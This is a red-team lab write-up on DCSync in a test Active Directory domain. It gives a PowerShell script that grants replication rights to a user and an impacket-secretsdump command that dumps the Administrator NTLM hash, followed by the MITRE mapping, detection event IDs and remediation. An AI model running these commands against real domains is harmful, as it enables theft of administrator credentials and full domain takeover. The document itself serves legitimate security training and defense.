# 05 — DCSync (Replication Rights → Administrator Hash)

#active-directory #redteam #dcsync #t1003.006 #ad-lab

## Lab Setup
- **Domain:** `lab.local`
- **DC:** `172.20.10.5`
- **Attacker user:** `pathan` (`Password123`)
- **Precondition:** `pathan` granted `DS-Replication-Get-Changes` and `DS-Replication-Get-Changes-All` on the domain

## Step 1 — Grant DCSync Rights (Win Server 22, PowerShell Admin)
```powershell
$domain = Get-ADDomain
$sid = (Get-ADUser pathan).SID
$dn = $domain.DistinguishedName
$acl = Get-Acl "AD:$dn"

$guid1 = New-Object System.Guid("1131f6aa-9c07-11d1-f79f-00c04fc2dcd2")
$guid2 = New-Object System.Guid("1131f6ad-9c07-11d1-f79f-00c04fc2dcd2")

$rule1 = New-Object System.DirectoryServices.ActiveDirectoryAccessRule($sid, "ExtendedRight", "Allow", $guid1, "All")
$rule2 = New-Object System.DirectoryServices.ActiveDirectoryAccessRule($sid, "ExtendedRight", "Allow", $guid2, "All")

$acl.AddAccessRule($rule1)
$acl.AddAccessRule($rule2)
Set-Acl -Path "AD:$dn" -AclObject $acl
```

## Step 2 — Dump Administrator Hash from Kali
```bash
impacket-secretsdump lab.local/pathan:Password123@172.20.10.5 -just-dc-user Administrator
```

## Result
```
Administrator:500:aad3b435b51404eeaad3b435b51404ee:<NTLM_HASH>:::
```
→ Domain Administrator NTLM hash obtained.

## MITRE ATT&CK
- **T1003.006** — OS Credential Dumping: DCSync

## Telemetry (DC Security Log)
- **4662** — Directory Service Access with `DS-Replication-Get-Changes` / `All`
- **5136** — Directory Service Changes (if auditing enabled)

## Remediation
- Restrict and audit accounts with replication rights (`DS-Replication-Get-Changes`).
- Monitor Event ID 4662 for replication access from non-DC hosts/accounts.
- Use tiered admin model and protect Domain Admin accounts.
